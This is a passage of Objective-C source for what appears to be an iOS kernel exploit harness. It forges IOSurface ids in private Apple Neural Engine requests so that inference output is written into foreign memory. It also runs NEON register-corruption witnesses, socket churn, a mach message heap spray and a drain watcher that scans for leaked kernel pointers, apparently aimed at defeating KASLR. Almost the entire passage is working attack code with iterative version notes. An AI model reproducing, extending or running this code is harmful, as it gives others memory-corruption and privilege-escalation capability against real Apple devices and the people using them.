}

/* Build the _ANERequest from OUR surfaces. Forge set = exactly these sids.
   inputIndices 0..253 -> overflow records [our sid][0xc0+k][1][1]. */
static int p044_ane_build_request(NSMutableString *out) {
    Class surfCls = NSClassFromString(@"_ANEIOSurfaceObject");
    Class reqCls = NSClassFromString(@"_ANERequest");
    if (!surfCls || !reqCls) {
        [out appendString:@"  _ANEIOSurfaceObject/_ANERequest missing\n"];
        return 0;
    }
    SEL wrapSel = NSSelectorFromString(@"objectWithIOSurface:");
    NSMutableArray *inputs = [NSMutableArray arrayWithCapacity:p044_req_in()];
    NSMutableArray *inIdx = [NSMutableArray arrayWithCapacity:p044_req_in()];
    uint32_t firstSid = 0, lastSid = 0;
    for (uint32_t i = 0; i < p044_req_in(); i++) {
        CFTypeRef s = p044_surface_create_poc(P044_REQ_IN_BYTES, (uint8_t)(0x41 + (i & 0xf)));
        if (!s) {
            [out appendFormat:@"  input surface %u create failed\n", i];
            return 0;
        }
        /* v63 per-input tile: pattern[i] when a comma list was given, else
           the single uniform tile. copyout output[i] = input_i's tile, so a
           127-value list writes a chosen 254-byte pattern (tiled to 512). */
        uint16_t tileI = p044FillTile;
        if (p044FillPatternCount > 0)
            tileI = p044FillPattern[i % p044FillPatternCount];
        if (p044FillTileValid || p044FillPatternCount > 0) {
            /* v62 CHOSEN-VALUE FILL: overwrite the whole input with the 2-byte
               fp16 tile T (LE). Uniform tile => min(model) output = exactly T
               at the output base => the sid-write carries CHOSEN content.
               Without the file, the 0x41..0x50 byte fill stays (its fp16 min
               0x4141 was the 128-fire's proven output). */
            if (p044_sfLock(s, 0, NULL) == 0) {
                uint8_t *b = (uint8_t *)p044_sfBase(s);
                size_t n = p044_sfAllocSz(s);
                if (b && n) {
                    for (size_t o = 0; o + 1 < n; o += 2) {
                        b[o] = (uint8_t)(tileI & 0xff);
                        b[o + 1] = (uint8_t)(tileI >> 8);
                    }
                }
                p044_sfUnlock(s, 0, NULL);
            }
        }
        uint32_t sid = p044_sfGetID(s);
        if (g_nSurf < 1024u) {
            g_surfs[g_nSurf++] = s;
            g_surfSids[g_nSurf - 1] = p044_sfGetID ? p044_sfGetID(s) : 0;   /* the sid-table fill */
        } else {
            P044_RELEASE(s);
        }
        if (!firstSid) firstSid = sid;
        lastSid = sid;
        if (g_forgeCount < FORGE_MAX) g_forgeSids[g_forgeCount++] = sid;
        id obj = ((id (*)(id, SEL, CFTypeRef))objc_msgSend)(surfCls, wrapSel, s);
        if (!obj) {
            [out appendFormat:@"  _ANEIOSurfaceObject wrap failed at %u\n", i];
            return 0;
        }
        [inputs addObject:obj];
        [inIdx addObject:@(i)];
    }
    NSMutableArray *outputs = [NSMutableArray array];
    NSMutableArray *outIdx = [NSMutableArray array];
    if (g_foreignOutSid != 0 && p044_sfLookup) {
        /* v52 OUTPUT-SID LANE: the output buffer is a FOREIGN surface resolved
           by global id. Consumer resolves sid -> IOSurface, validates size
           (0x4000 matches A's expected output), validates symbol 0, maps it,
           and the ANE writes the inference result into THEIR memory. No race,
           no clobber, no second fire. g_p044_outSid = foreign sid so the
           spilled out-entry (if the fill hits) carries the foreign sid. */
        CFTypeRef f = p044_sfLookup(g_foreignOutSid);
        if (!f) {
            [out appendFormat:@"  [v52] foreign sid %u no longer resolves — fallback to own output\n",
                g_foreignOutSid];
            g_foreignOutSid = 0;
        } else {
            /* v57 SID-ALIAS RE-VALIDATION (note 129 risk): the target was picked
               PRE-CREATION from census band 162–610; our staged inputs got sids
               161..878. If the foreign surface died between census and build, a
               NEW surface (ours or system) can now hold this sid — the lane
               would silently write OUR memory and invalidate the experiment.
               Re-check post-creation: (a) resolved object must NOT be one of our
               staged surfaces, (b) size must still be 0x4000, (c) refresh the
               pre-fire snapshot so the pre/post diff measures only the fire. */
            int aliased = 0;
            NSString *gwhy = nil;
            uint32_t fSid = p044_sfGetID ? p044_sfGetID(f) : 0;
            for (uint32_t k = 0; k < g_nSurf; k++) {
                if (g_surfSids[k] && g_surfSids[k] == fSid) { aliased = 1; break; }
            }
            /* v62: held guest surface alias guard (same rationale as census) */
            if (!aliased && g_guestHold && CFEqual(g_guestHold, f)) aliased = 1;
            if (aliased) {
                [out appendFormat:@"  [v57] SID ALIAS: sid %u now resolves to one of OUR "
                                  @"surfaces (re-created post-census) — lane dropped, own output\n",
                    g_foreignOutSid];
                P044_RELEASE(f);
                g_foreignOutSid = 0;
            } else {
            uint32_t fsid = p044_sfGetID ? p044_sfGetID(f) : g_foreignOutSid;
            size_t fsz = p044_sfAllocSz ? p044_sfAllocSz(f) : 0;
            if (p044TargetSidOverride && fsid != p044TargetSidOverride) {
                /* v62: the guest handed us ITS GetID; lookup(arg) resolved a
                   surface with a DIFFERENT id — the id spaces are NOT one
                   round-trip (matches the 128-fire 310→312535552 anomaly).
                   Arming now would write a stranger's surface while we claim
                   the guest's. Honesty: drop the lane; the round-trip line in
                   the census tells us what the space really is. */
                [out appendFormat:@"  [v62] FILE-TARGET round-trip BROKEN: arg=%u resolved GetID=%u — lane dropped (no honest aim at the guest surface)\n",
                    p044TargetSidOverride, fsid];
                P044_RELEASE(f);
                g_foreignOutSid = 0;
            } else if (fsz != 0 && fsz != P044_REQ_OUT_BYTES) {
                [out appendFormat:@"  [v57] sid %u size changed %zu → own output fallback "
                                  @"(consumer validates size; not our 0x4000 target)\n",
                    fsid, fsz];
                P044_RELEASE(f);
                g_foreignOutSid = 0;
            } else if (!p044_target_gate(fsid, f, &gwhy)) {
                [out appendFormat:@"  [v78] target sid=%u REJECTED at arm time: %@ — lane dropped, own output\n",
                    fsid, gwhy];
                P044_RELEASE(f);
                g_foreignOutSid = 0;
            } else {
                /* v57: refresh pre-fire snapshot + useCount at arm time */
                if (p044_sfLock(f, 1, NULL) == 0) {
                    uint8_t *b = (uint8_t *)p044_sfBase(f);
                    if (b) {
                        memcpy(g_foreignSnap, b, sizeof(g_foreignSnap)); g_foreignSnapValid = 1;
                        /* v62: file-target pre-fire FULL dump — the guest-loop
                           oracle pairs with this (guest re-reads post-fire). */
                        if (p044TargetSidOverride) {
                            p044_write_bin(@"p044_target_pre.bin", b, sizeof(g_foreignSnap));
                            [out appendString:@"  [v62] pre-fire full dump -> Documents/p044_target_pre.bin\n"];
                            p044_slot_audit(out, "pre-fire");
                        }
                    }
                    p044_sfUnlock(f, 1, NULL);
                }
                g_foreignUsePre = p044_sfUseCount ? p044_sfUseCount(f) : 0;
                id obj = ((id (*)(id, SEL, CFTypeRef))objc_msgSend)(surfCls, wrapSel, f);
                P044_RELEASE(f);
                if (!obj) {
                    [out appendString:@"  [v52] foreign output _ANEIOSurfaceObject wrap failed — fallback to own output\n"];
                    g_foreignOutSid = 0;
                } else {
                    g_p044_outSid = fsid; /* spilled out-entry will carry the FOREIGN sid */
                    [outputs addObject:obj];
                    [outIdx addObject:@0];
                    [out appendFormat:@"  [v57] OUTPUT-SID LANE ARMED: output = sid=%u size=%zu "
                                      @"useCount=%u (post-creation re-validated + snapshot refreshed)\n",
                        fsid, fsz, g_foreignUsePre];
                }
            }
            }
        }
    }
    if (outputs.count == 0) {
        CFTypeRef s = p044_surface_create_poc(P044_REQ_OUT_BYTES, 0x61);
        if (!s) {
            [out appendString:@"  output surface create failed\n"];
            return 0;
        }
        uint32_t sid = p044_sfGetID(s);
        if (g_nSurf < 1024u) {
            g_surfs[g_nSurf++] = s;
            g_surfSids[g_nSurf - 1] = p044_sfGetID ? p044_sfGetID(s) : 0;   /* the sid-table fill */
        } else {
            P044_RELEASE(s);
        }
        g_p044_outSid = sid; /* v61: output entry lands at symbolIndex 191 (0xbf) with the 191-in request */
        if (g_guestHoldANE) {
            /* v69: publish while the whole request set is still alive.
               Round 6: process unsuspended 251s (maxGap 2.1s, rendered 248.9s)
               and sid 621 still did not resolve AFTER cleanup released the
               other surfaces. The mid-tap band did resolve. */
            p044_write_text(@"p044_live_sid.txt",
                [NSString stringWithFormat:@"%u\n", sid]);
            [out appendFormat:@"  [v69] LIVE SID %u written to Documents/p044_live_sid.txt (request surfaces still alive)\n", sid];
            p044_write_log(out);
        }
        if (g_forgeCount < FORGE_MAX) g_forgeSids[g_forgeCount++] = sid;
        id obj = ((id (*)(id, SEL, CFTypeRef))objc_msgSend)(surfCls, wrapSel, s);
        if (!obj) {
            [out appendString:@"  output _ANEIOSurfaceObject wrap failed\n"];
            return 0;
        }
        [outputs addObject:obj];
        [outIdx addObject:@0];
    }
    g_aneReq = ((id (*)(id, SEL, id, id, id, id, id))objc_msgSend)(reqCls,
        NSSelectorFromString(@"requestWithInputs:inputIndices:outputs:outputIndices:procedureIndex:"),
        inputs, inIdx, outputs, outIdx, @(p044_proc_idx()));
    if (!g_aneReq) {
        [out appendString:@"  _ANERequest create failed\n"];
        return 0;
    }
    BOOL valid = NO;
    SEL vSel = NSSelectorFromString(@"validate");
    if ([g_aneReq respondsToSelector:vSel]) {
        valid = ((BOOL (*)(id, SEL))objc_msgSend)(g_aneReq, vSel);
    }
    [out appendFormat:@"  request: inputs=%u outputs=1 procIdx=%u sids=%u..%u validate=%d (forge set=%u)\n",
        (unsigned)p044_req_in(), (unsigned)p044_proc_idx(), firstSid, lastSid, valid, g_forgeCount];
    return 1;
}

/* The fire. Same sharedConnection the model was loaded on. qos 2 (PoC). */
static int p044_ane_client_fire(NSMutableString *out) {
    if (!g_aneClient || !g_aneModelObj || !g_aneReq) return -1;
    SEL fireSel = NSSelectorFromString(@"doEvaluateDirectWithModel:options:request:qos:error:");
    if (![g_aneClient respondsToSelector:fireSel]) {
        [out appendString:@"  doEvaluateDirectWithModel selector missing\n"];
        return -1;
    }
    NSError *err = nil;
    BOOL ok = ((BOOL (*)(id, SEL, id, id, id, unsigned, NSError **))objc_msgSend)(
        g_aneClient, fireSel,
        g_aneModelObj, @{}, g_aneReq, (unsigned)2, &err);
    [out appendFormat:@"  doEvaluateDirectWithModel ok=%d err=%@\n", ok,
        err ? err.localizedDescription : @"<nil>"];
    /* v75b: surface the client-side reject CODE — localizedDescription hid it
       ("<nil>" even when the kernel/client checked). domain+code = the decode. */
    if (err) {
        [out appendFormat:@"  [v75b] err domain=%@ code=%ld\n", err.domain, (long)err.code];
    } else {
        [out appendString:@"  [v75b] no NSError object — reject was silent (client returned NO without err)\n"];
    }
    return ok ? 1 : 0;
}

/* v72: a distinct _ANEClient would let one process overlap A+B. Run#1
   showed a raw IOConnect is unbound (sel0 kr=0x5). Probe class methods;
   only use a result that is not sharedConnection. */
static id p044_try_second_client(NSMutableString *out) {
    Class Client = NSClassFromString(@"_ANEClient");
    if (!Client) {
        [out appendString:@"  [v72] _ANEClient class missing\n"];
        return nil;
    }
    id shared = ((id (*)(id, SEL))objc_msgSend)(Client, NSSelectorFromString(@"sharedConnection"));
    static const char *names[] = {
        "sharedPrivilegedConnection", "newConnection", "primaryConnection",
        "standaloneConnection", "connection", NULL
    };
    for (int i = 0; names[i]; i++) {
        SEL s = NSSelectorFromString(@(names[i]));
        if (![Client respondsToSelector:s]) {
            [out appendFormat:@"  [v72] _ANEClient +%s: no\n", names[i]];
            continue;
        }
        id c = ((id (*)(id, SEL))objc_msgSend)(Client, s);
        [out appendFormat:@"  [v72] _ANEClient +%s -> %p%s\n", names[i], c,
            (c && c != shared) ? " DISTINCT" : " (same/nil)"];
        if (c && c != shared) return c;
    }
    [out appendString:@"  [v72] one-app second client UNAVAILABLE — two Direct evaluates serialize on sharedConnection (note 181). Guest p044_guest.txt=directB is the overlap.\n"];
    return nil;
}

/* v71/v72 Direct B: load XVRC27_127inmin_1out. Client is g_aneBClient
   (distinct) or g_aneClient (guest loop / shared). Load only. */
static int p044_ane_load_b(NSMutableString *out) {
    Class Model = NSClassFromString(@"_ANEModel");
    Class Client = NSClassFromString(@"_ANEClient");
    NSURL *url = [[NSBundle mainBundle] URLForResource:MODEL_B_NAME withExtension:@"mlmodelc"];
    if (!Model || !Client || !url) {
        [out appendFormat:@"  [v71] Direct B missing cls/url model=%@\n", MODEL_B_NAME];
        return 0;
    }
    id client = g_aneBClient ?: g_aneClient;
    if (!client) {
        client = ((id (*)(id, SEL))objc_msgSend)(Client, NSSelectorFromString(@"sharedConnection"));
        g_aneClient = client;
    }
    if (!client) {
        [out appendString:@"  [v71] Direct B sharedConnection nil\n"];
        return 0;
    }
    id model = ((id (*)(id, SEL, id, id, id, id))objc_msgSend)(
        Model, NSSelectorFromString(@"modelAtURLWithSourceURL:sourceURL:key:cacheURLIdentifier:"),
        url, url, @"p044b", @"p044b");
    if (!model) {
        [out appendString:@"  [v71] Direct B _ANEModel create nil\n"];
        return 0;
    }
    NSError *err = nil;
    SEL compileSel = NSSelectorFromString(@"compileModel:options:qos:error:");
    SEL loadSel = NSSelectorFromString(@"doLoadModel:options:qos:error:");
    if ([client respondsToSelector:compileSel]) {
        ((BOOL (*)(id, SEL, id, id, unsigned, NSError **))objc_msgSend)(
            client, compileSel, model, @{}, 2, &err);
    }
    if ([client respondsToSelector:loadSel]) {
        ((BOOL (*)(id, SEL, id, id, unsigned, NSError **))objc_msgSend)(
            client, loadSel, model, @{}, 2, &err);
    }
    uint64_t h = 0;
    SEL phSel = NSSelectorFromString(@"programHandle");
    if ([model respondsToSelector:phSel]) {
        h = ((unsigned long long (*)(id, SEL))objc_msgSend)(model, phSel);
    }
    [out appendFormat:@"  [v71] Direct B programHandle=0x%llx err=%@ (%s) model=%@\n",
        (unsigned long long)h, err.localizedDescription ?: @"ok",
        h != 0 ? "armed — first evaluate is the concurrent consume" : "handle=0",
        MODEL_B_NAME];
    g_aneBModel = model;
    g_aneBOk = (h != 0);
    return g_aneBOk;
}

/* v71: 127 in + 1 out = 128 records. MemoryMap consumes (count gate is >128). */
static int p044_ane_build_request_b(NSMutableString *out) {
    Class surfCls = NSClassFromString(@"_ANEIOSurfaceObject");
    Class reqCls = NSClassFromString(@"_ANERequest");
    if (!surfCls || !reqCls) {
        [out appendString:@"  [v71] Direct B _ANEIOSurfaceObject/_ANERequest missing\n"];
        return 0;
    }
    SEL wrapSel = NSSelectorFromString(@"objectWithIOSurface:");
    NSMutableArray *inputs = [NSMutableArray arrayWithCapacity:P044_B_IN];
    NSMutableArray *inIdx = [NSMutableArray arrayWithCapacity:P044_B_IN];
    uint32_t firstSid = 0, lastSid = 0;
    for (uint32_t i = 0; i < P044_B_IN; i++) {
        CFTypeRef s = p044_surface_create_poc(P044_REQ_IN_BYTES, (uint8_t)(0x51 + (i & 0xf)));
        if (!s) {
            [out appendFormat:@"  [v71] Direct B input %u create failed\n", i];
            return 0;
        }
        uint32_t sid = p044_sfGetID(s);
        if (g_nSurf < 1024u) {
            g_surfs[g_nSurf] = s;
            g_surfSids[g_nSurf] = p044_sfGetID ? p044_sfGetID(s) : 0;   /* the sid-table fill */
            g_nSurf++;
        } else P044_RELEASE(s);
        if (!firstSid) firstSid = sid;
        lastSid = sid;
        id obj = ((id (*)(id, SEL, CFTypeRef))objc_msgSend)(surfCls, wrapSel, s);
        if (!obj) {
            [out appendFormat:@"  [v71] Direct B wrap failed at %u\n", i];
            return 0;
        }
        [inputs addObject:obj];
        [inIdx addObject:@(i)];
    }
    CFTypeRef os = p044_surface_create_poc(P044_REQ_OUT_BYTES, 0x62);
    if (!os) {
        [out appendString:@"  [v71] Direct B output create failed\n"];
        return 0;
    }
    g_aneBOutSid = p044_sfGetID(os);
    if (g_nSurf < 1024u) {
        g_surfs[g_nSurf] = os;
        g_surfSids[g_nSurf] = p044_sfGetID ? p044_sfGetID(os) : 0;   /* the sid-table fill */
        g_nSurf++;
    } else P044_RELEASE(os);
    id oobj = ((id (*)(id, SEL, CFTypeRef))objc_msgSend)(surfCls, wrapSel, os);
    if (!oobj) {
        [out appendString:@"  [v71] Direct B output wrap failed\n"];
        return 0;
    }
    g_aneBReq = ((id (*)(id, SEL, id, id, id, id, id))objc_msgSend)(reqCls,
        NSSelectorFromString(@"requestWithInputs:inputIndices:outputs:outputIndices:procedureIndex:"),
        inputs, inIdx, @[oobj], @[@0], @0);
    if (!g_aneBReq) {
        [out appendString:@"  [v71] Direct B _ANERequest create failed\n"];
        return 0;
    }
    BOOL valid = NO;
    SEL vSel = NSSelectorFromString(@"validate");
    if ([g_aneBReq respondsToSelector:vSel]) {
        valid = ((BOOL (*)(id, SEL))objc_msgSend)(g_aneBReq, vSel);
    }
    [out appendFormat:@"  [v71] Direct B request: inputs=%u outputs=1 records=128 (MemoryMap CONSUMES) sids=%u..%u outSid=%u validate=%d\n",
        (unsigned)P044_B_IN, firstSid, lastSid, g_aneBOutSid, valid];
    return 1;
}

static int p044_ane_client_fire_b(NSMutableString *out) {
    id client = g_aneBClient ?: g_aneClient;
    if (!client || !g_aneBModel || !g_aneBReq) return -1;
    SEL fireSel = NSSelectorFromString(@"doEvaluateDirectWithModel:options:request:qos:error:");
    if (![client respondsToSelector:fireSel]) {
        [out appendString:@"  [v71] Direct B doEvaluateDirectWithModel selector missing\n"];
        return -1;
    }
    NSError *err = nil;
    BOOL ok = ((BOOL (*)(id, SEL, id, id, id, unsigned, NSError **))objc_msgSend)(
        client, fireSel,
        g_aneBModel, @{}, g_aneBReq, (unsigned)2, &err);
    [out appendFormat:@"  [v71] Direct B doEvaluateDirectWithModel ok=%d err=%@\n", ok,
        err ? err.localizedDescription : @"<nil>"];
    return ok ? 1 : 0;
}

#pragma mark - NEON witnesses (v25 overlay — not the 3072 engine)

typedef struct {
    uint64_t magic[64] __attribute__((aligned(16)));
    uint64_t sample[64] __attribute__((aligned(16)));   /* v81: the self-sample */
    volatile uint64_t iters;                            /* v81: scan cycles */
    volatile uint64_t diffs;                            /* v81: restored-state
                                                            corruptions — the
                                                            canary hit counter */
    pthread_t th;
    thread_act_t port;
    volatile int ready;
    volatile int quit;
} neon_wit_t;

static neon_wit_t g_witness[NEON_WITNESS_COUNT];

static void *neon_witness_worker(void *arg) {
    neon_wit_t *w = (neon_wit_t *)arg;
    w->ready = 1;
    while (!w->quit) {
        __asm__ volatile(
            "ld1 {v0.2d, v1.2d, v2.2d, v3.2d}, [%0], #64   \n"
            "ld1 {v4.2d, v5.2d, v6.2d, v7.2d}, [%0], #64   \n"
            "ld1 {v8.2d, v9.2d, v10.2d, v11.2d}, [%0], #64 \n"
            "ld1 {v12.2d, v13.2d, v14.2d, v15.2d}, [%0], #64\n"
            "ld1 {v16.2d, v17.2d, v18.2d, v19.2d}, [%0], #64\n"
            "ld1 {v20.2d, v21.2d, v22.2d, v23.2d}, [%0], #64\n"
            "ld1 {v24.2d, v25.2d, v26.2d, v27.2d}, [%0], #64\n"
            "ld1 {v28.2d, v29.2d, v30.2d, v31.2d}, [%0]    \n"
            :
            : "r"(w->magic)
            : "v0","v1","v2","v3","v4","v5","v6","v7",
              "v8","v9","v10","v11","v12","v13","v14","v15",
              "v16","v17","v18","v19","v20","v21","v22","v23",
              "v24","v25","v26","v27","v28","v29","v30","v31", "memory");
        /* pure-ALU spin: NEON stays loaded, no syscall (the preemption
           window — the kernel saves/restores through the thread-zone
           NEON save buffer on every switch) */
        for (volatile int s = 0; s < 64; s++) {
            __asm__ volatile("nop");
        }
        /* v81 THE SELF-SAMPLE (the 26.5 receipts: the suspend+get_state RPC
           family returns MIG_BAD_ARGUMENTS 0x10000003 on 23F77 — 1540 READ
           FAILs; the exception path delivers the state but the thread dies
           on the failed reply). The worker reads its OWN registers instead:
           a write into the save buffer between save and restore loads
           corrupted magic into the live regs — this stp catches it BEFORE
           the next ld1 reload erases it. NO kernel RPC. */
        __asm__ volatile(
            "stp q0, q1, [%0, #0]\n"
            "stp q2, q3, [%0, #32]\n"
            "stp q4, q5, [%0, #64]\n"
            "stp q6, q7, [%0, #96]\n"
            "stp q8, q9, [%0, #128]\n"
            "stp q10, q11, [%0, #160]\n"
            "stp q12, q13, [%0, #192]\n"
            "stp q14, q15, [%0, #224]\n"
            "stp q16, q17, [%0, #256]\n"
            "stp q18, q19, [%0, #288]\n"
            "stp q20, q21, [%0, #320]\n"
            "stp q22, q23, [%0, #352]\n"
            "stp q24, q25, [%0, #384]\n"
            "stp q26, q27, [%0, #416]\n"
            "stp q28, q29, [%0, #448]\n"
            "stp q30, q31, [%0, #480]\n"
            :
            : "r"(w->sample)
            : "memory");
        w->iters++;
        for (int q = 0; q < 64; q++) {
            if (w->sample[q] != w->magic[q]) {
                w->diffs++;
                break;   /* one hit per iteration is the receipt */
            }
        }
    }
    return NULL;
}

#pragma mark - Churn + watcher threads

static volatile int g_churn_go = 0;

static void *churn_worker(void *arg) {
    while (g_churn_go) {
        int fds[CHURN_BATCH];
        for (int i = 0; i < CHURN_BATCH; i++) {
            fds[i] = socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6);
        }
        for (int i = 0; i < CHURN_BATCH; i++) {
            if (fds[i] >= 0) close(fds[i]);
        }
        usleep(1);
    }
    return NULL;
}

/* Watcher: continuous recv over the queued DRAIN array while the delayed
   write is in flight. Inline drain corrupted -> event 2. Port-kind drain
   rejected by the kernel -> event 3. Runs until g_watch_go = 0. */
static mach_port_t *g_watchDrain = NULL;
static uint8_t *g_watchScanned = NULL;
static volatile int g_watch_go = 0;

static void *watch_worker(void *arg) {
    uint8_t expected[PAYLOAD_SIZE];
    uint8_t actual[PAYLOAD_SIZE];
    while (g_watch_go) {
        if (g_watchDrain) {
            for (uint32_t i = 0; i < DRAIN_COUNT; i++) {
                if (!g_watchDrain[i] || g_watchScanned[i]) continue;
                uint32_t corruptSize = 0;
                kern_return_t kr = recv_msg_sz(g_watchDrain[i], actual, 0, &corruptSize,
                                               P044_EXPECT_INLINE);
                if (kr == MACH_MSG_SUCCESS) {
                    g_watchScanned[i] = 1;
                    fill_payload(expected, i, 2);
                    if (memcmp(actual, expected, PAYLOAD_SIZE) != 0) {
                        kptr_scan(actual, i, NULL);
                        ev_push(2, i, kr, actual, 0);
                    }
                } else if (kr != MACH_RCV_TIMED_OUT && kr != MACH_RCV_INVALID_NAME) {
                    g_watchScanned[i] = 1;
                    ev_push(3, i, kr, NULL, corruptSize);
                }
            }
        }
        usleep(0);
    }
    return NULL;
}

#pragma mark - Implementation


/* ── v82 (2026-11-22, the 14:21 24B156 receipt): the RPC wall is 23F77-only.
   The v81 external scan (suspend + get_state per witness) was compile-time
   dead because every call returned MIG_BAD_ARGUMENTS (0x10000003) on 26.5.
   The 17 receipt proved the family ALIVE off-23F77 — so the block is now
   RUNTIME-selected, not #if'd. Returns 1 only when a witness thread both
   suspends AND yields a full ARM_NEON_STATE64 reply (132 words). Panic-free:
   a failed suspend is simply an honest 0. */
static int p044_neon_rpc_alive(void)
{
    for (int k = 0; k < NEON_WITNESS_COUNT; k++) {
        neon_wit_t *w = &g_witness[k];
        if (!w->th) continue;
        thread_act_t expect = (thread_act_t)pthread_mach_thread_np(w->th);
        if (!expect) continue;                     /* the pthread is gone */
        kern_return_t skr = thread_suspend(expect);
        if (skr != KERN_SUCCESS) return 0;   /* the wall is uniform — one
                                                honest sample decides (no 32x
                                                retry per scan on 23F77) */
        arm_neon_state64_t st;
        mach_msg_type_number_t cnt = ARM_NEON_STATE64_COUNT;
        kern_return_t gkr = thread_get_state(expect, ARM_NEON_STATE64,
                                             (thread_state_t)&st, &cnt);
        thread_resume(expect);
        if (gkr == KERN_SUCCESS && cnt == ARM_NEON_STATE64_COUNT)
            return 1;
        return 0;                                  /* one honest sample decides */
    }
    return 0;
}

@implementation P044AksKaslrReach

/* v55a: PoC-parity resolver (ViewController.m find_bundled_model_path lines
   177-201). THREE candidates, including bundle resourcePath ITSELF — the PoC's
   project copied model.mil/options.plist/weights1.bin FLAT into the bundle root,
   and a subfolder under a synchronized root group gets flattened the same way.
   v55 only checked the model/ dir → "MIL bundle incomplete" on device. */
+ (NSURL *)findMilModelURL:(NSMutableString *)out {
    NSBundle *bundle = [NSBundle mainBundle];
    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableArray<NSString *> *cands = [NSMutableArray array];
    NSString *res = [bundle pathForResource:@"model" ofType:nil];
    if (res) [cands addObject:res];
    [cands addObject:[bundle.resourcePath stringByAppendingPathComponent:@"model"]];
    [cands addObject:bundle.resourcePath];
    for (NSString *c in cands) {
        BOOL isDir = NO;
        if (![fm fileExistsAtPath:c isDirectory:&isDir] || !isDir) continue;
        NSString *mil = [c stringByAppendingPathComponent:@"model.mil"];
        NSString *opt = [c stringByAppendingPathComponent:@"options.plist"];
        NSString *w = [c stringByAppendingPathComponent:@"weights1.bin"];
        BOOL okM = [fm fileExistsAtPath:mil];
        BOOL okO = [fm fileExistsAtPath:opt];
        BOOL okW = [fm fileExistsAtPath:w];
        if (okM && okO && okW) {
            [out appendFormat:@"  MIL bundle complete: %@\n", c];
            return [NSURL fileURLWithPath:c isDirectory:YES];
        }
        [out appendFormat:@"  MIL candidate %@: mil=%d opts=%d weights=%d\n",
            [c isEqualToString:bundle.resourcePath] ? @"<bundle-root>" : c.lastPathComponent,
            okM, okO, okW];
    }
    [out appendString:@"  MIL bundle incomplete — mlmodelc fallback\n"];
    return nil;
}

+ (NSURL *)findCoreMLModelURL:(NSMutableString *)out {
    [out appendString:@"\n=== PHASE 1: Find CoreML model ===\n"];

    NSBundle *bundle = [NSBundle mainBundle];

    NSURL *compiledURL = [bundle URLForResource:p044_model_name() withExtension:@"mlmodelc"];
    if (compiledURL) {
        [out appendFormat:@"  Found compiled model: %@\n", compiledURL.path];
        return compiledURL;
    }

    NSURL *sourceURL = [bundle URLForResource:p044_model_name() withExtension:@"mlmodel"];
    if (!sourceURL) {
        NSString *sourcePath = [bundle.resourcePath stringByAppendingPathComponent:
                               [p044_model_name() stringByAppendingPathExtension:@"mlmodel"]];
        if ([[NSFileManager defaultManager] fileExistsAtPath:sourcePath]) {
            sourceURL = [NSURL fileURLWithPath:sourcePath];
        }
    }

    if (!sourceURL) {
        [out appendString:@"  STOP: No .mlmodelc or .mlmodel in bundle\n"];
        [out appendFormat:@"  Bundle: %@\n", bundle.bundlePath];
        return nil;
    }

    [out appendFormat:@"  Found source model: %@\n", sourceURL.path];
    NSError *err = nil;
    NSURL *compiled = [MLModel compileModelAtURL:sourceURL error:&err];
    if (!compiled) {
        [out appendFormat:@"  STOP: compile failed: %@\n", err.localizedDescription];
        return nil;
    }
    [out appendFormat:@"  Compiled to: %@\n", compiled.path];
    return compiled;
}

+ (MLModel *)loadCoreMLModel:(NSURL *)modelURL out:(NSMutableString *)out {
    [out appendString:@"\n=== PHASE 2: Load CoreML model ===\n"];

    MLModelConfiguration *configuration = [[MLModelConfiguration alloc] init];
    configuration.computeUnits = MLComputeUnitsAll;

    NSError *err = nil;
    MLModel *model = [MLModel modelWithContentsOfURL:modelURL
                                       configuration:configuration
                                               error:&err];
    if (!model) {
        [out appendFormat:@"  STOP: MLModel load failed: %@\n", err.localizedDescription];
        return nil;
    }

    [out appendString:@"  MLModel loaded successfully\n"];
    return model;
}

+ (MLDictionaryFeatureProvider *)createFeatures:(NSMutableString *)out {
    [out appendFormat:@"\n=== PHASE 3: Create %u input features ===\n", INPUT_COUNT];

    NSMutableDictionary<NSString *, MLFeatureValue *> *features =
        [NSMutableDictionary dictionaryWithCapacity:INPUT_COUNT];
    double expected = 0.0;
    uint32_t tailStart = INPUT_COUNT - (g_forgeCount ? FORGE_COUNT : 0);

    for (uint32_t i = 0; i < INPUT_COUNT; i++) {
        double value;
        if (g_forgeCount && i >= tailStart) {
            /* v47 E3: last input slots stage the forge sids. Sid field =
               staged input u32 (P080/P075 mechanism). */
            value = (double)g_forgeSids[(i - tailStart) % g_forgeCount];
        } else {
            value = (double)(i + 1);
        }
        /* v61: the handwritten MIL names inputs in_0..in_190 (no padding);
           the old x_%03u names never bound for the handwritten bundle.
           providerB keeps x_%03u — model B is the Xcode-compiled bundle. */
        NSString *name = [NSString stringWithFormat:@"in_%u", i];

        NSError *err = nil;
        MLMultiArray *array = [[MLMultiArray alloc] initWithShape:@[@1]
                                                        dataType:MLMultiArrayDataTypeDouble
                                                           error:&err];
        if (!array) {
            [out appendFormat:@"  STOP: MLMultiArray failed for %@: %@\n",
                name, err.localizedDescription];
            return nil;
        }
        array[0] = @(value);
        features[name] = [MLFeatureValue featureValueWithMultiArray:array];
        expected += value;
    }

    [out appendFormat:@"  Created %u features, expected sum=%.0f\n", INPUT_COUNT, expected];
    g_expectedSum = expected; /* v59: for PHASE 6f output-match scan */
    if (g_forgeCount) {
        [out appendFormat:@"  v47 FORGE TAIL: slots %u..%u (%u slots) carry forge sids (head sid_C=%u)\n",
            tailStart, INPUT_COUNT - 1, FORGE_COUNT, g_forgeSids[0]];
        NSMutableString *tail = [NSMutableString string];
        for (uint32_t i = tailStart; i < INPUT_COUNT; i++) {
            [tail appendFormat:(i > tailStart) ? @",%u" : @"%u",
                g_forgeSids[(i - tailStart) % g_forgeCount]];
        }
        [out appendFormat:@"  tail=[%@]\n", tail];
    }

    NSError *err = nil;
    MLDictionaryFeatureProvider *provider =
        [[MLDictionaryFeatureProvider alloc] initWithDictionary:features error:&err];
    if (!provider) {
        [out appendFormat:@"  STOP: FeatureProvider failed: %@\n", err.localizedDescription];
        return nil;
    }

    [out appendString:@"  FeatureProvider created\n"];
    return provider;
}

/* v24 spray: proven mixed layout + last-8 port-kind tail. */
+ (pair_t *)sprayOut:(NSMutableString *)out drain:(mach_port_t **)outDrain {
    [out appendFormat:@"\n=== PHASE 4: Spray mach_msg pairs=%u msgh=0x%x kdata=0x%x payload=0x%x (every %u victim = port-kind + last %u port-kind) ===\n",
        PAIR_COUNT, P044_MSG_SIZE, P044_KDATA_SIZE, PAYLOAD_SIZE, PORT_VICTIM_EVERY, TAIL_PORTK_COUNT];

    mach_port_t *drain = calloc(DRAIN_COUNT, sizeof(*drain));
